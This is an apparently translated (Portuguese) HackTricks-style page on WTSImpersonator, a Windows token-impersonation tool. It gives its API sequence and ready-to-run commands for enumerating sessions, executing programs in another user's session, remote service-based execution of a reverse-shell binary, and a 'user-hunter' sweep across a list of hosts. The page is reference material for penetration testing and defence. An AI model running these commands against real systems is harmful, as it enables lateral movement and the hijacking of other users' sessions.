# <span class="translation-source-anchor" id="wts-impersonator"></span>Imitador do WTS

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, de Omri Baso, usa APIs dos Serviços de Terminal do Windows, expostas por meio do pipe nomeado RPC `\\pipe\LSM_API_service`, para enumerar sessões iniciadas e iniciar um processo com o token de um usuário selecionado. Ele oferece suporte à enumeração e execução locais, além de fluxos de trabalho remotos baseados em serviços.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Funcionalidade principal

Seu fluxo de execução local usa a seguinte sequência de APIs:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Módulos e uso

- **Enumerar usuários:** A ferramenta pode enumerar sessões no host local ou em um host remoto.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - Para uso remoto, especifique um endereço IP ou nome de host:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Executar comandos:** Os módulos `exec` e `exec-remote` precisam de um contexto de serviço. A Microsoft documenta que `WTSQueryUserToken` exige que o chamador seja executado como `LocalSystem` com o privilégio `SE_TCB_NAME`.<sup>[[2]](#references)</sup>

  - Execução de comandos local:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - O PsExec pode iniciar um prompt de comando `LocalSystem` para testes:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Execução remota de comandos:** O modo remoto cria um serviço no destino em um fluxo de trabalho semelhante ao do PsExec e, portanto, requer permissões para instalar e iniciar esse serviço.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Busca de usuários:** O módulo `user-hunter` pesquisa uma lista de hosts em busca da sessão de um usuário específico e tenta executar o programa fornecido nesse contexto.<sup>[[1]](#references)</sup>
  - Exemplo de uso:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: função `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
